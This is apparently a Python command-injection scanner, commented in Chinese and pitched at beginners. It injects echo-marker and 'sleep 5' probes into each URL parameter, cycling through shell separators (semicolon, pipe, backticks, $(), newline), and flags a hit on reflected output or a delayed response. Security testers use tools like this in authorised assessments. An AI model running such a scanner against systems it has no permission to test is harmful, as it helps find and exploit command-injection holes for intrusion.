# -*- coding: utf-8 -*-
"""cmd_inject.py —— 命令注入扫描（小白版：只填一个 URL）

两类判据，任一条成立就算确认：
1. 回显型：注入 echo W7XK，页面里出现 W7XK。
2. 延时型：注入 sleep 5，响应比正常慢了一半以上（命令被真执行了）。
分隔符会自动轮一遍：分号、竖线、与运算、反引号、美元括号、换行 —— 不用你懂 shell。
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from vuln_common import *   # noqa: F401,F403

MARK = "W7XK"


def scan(args):
    p = mk_probe(args)
    if not args.quiet:
        info(param_line(p))
    rows = []
    for param in p.params:
        base = p.baseline(param)
        if base.status == 0:
            bad("参数 %s 请求失败，跳过" % param)
            continue
        bval = p.base_value(param)
        hit = False

        if args.technique in ("echo", "both"):
            for name, pl in CMD_PAYLOADS:
                r = p.send(param, bval + pl)
                if r.status == 0:
                    continue
                if MARK in r.text and MARK not in base.text:
                    rows.append(verdict("high", "cmd", "命令注入（回显 %s）" % name,
                                        param, bval + pl, snippet(r.text, MARK, 56)))
                    ok("%s：%s 出回显" % (param, name))
                    hit = True
                    break

        if not hit and args.technique in ("time", "both"):
            for name, pl in CMD_TIME:
                r = p.send(param, bval + pl)
                if r.status == 0:
                    continue
                if time_gain(base, r, 5):
                    rows.append(verdict("high", "cmd", "命令注入（延时 %s）" % name,
                                        param, bval + pl,
                                        "正常 %.2fs 到注入后 %.2fs" % (base.elapsed, r.elapsed)))
                    ok("%s：%s 延迟生效" % (param, name))
                    hit = True
                    break

        if not hit:
            warn("%s：没有回显也没延时" % param)
    return rows


def main():
    ap = base_parser("命令注入扫描：只填 --url，分隔符自动轮")
    ap.add_argument("--technique", default="both", choices=["echo", "time", "both"],
                    help="echo=看回显（快）；time=看延迟（慢但可靠）；both=都试")
    a = ap.parse_args()
    return done(scan(a), a, "命令注入结论")


if __name__ == "__main__":
    sys.exit(main())
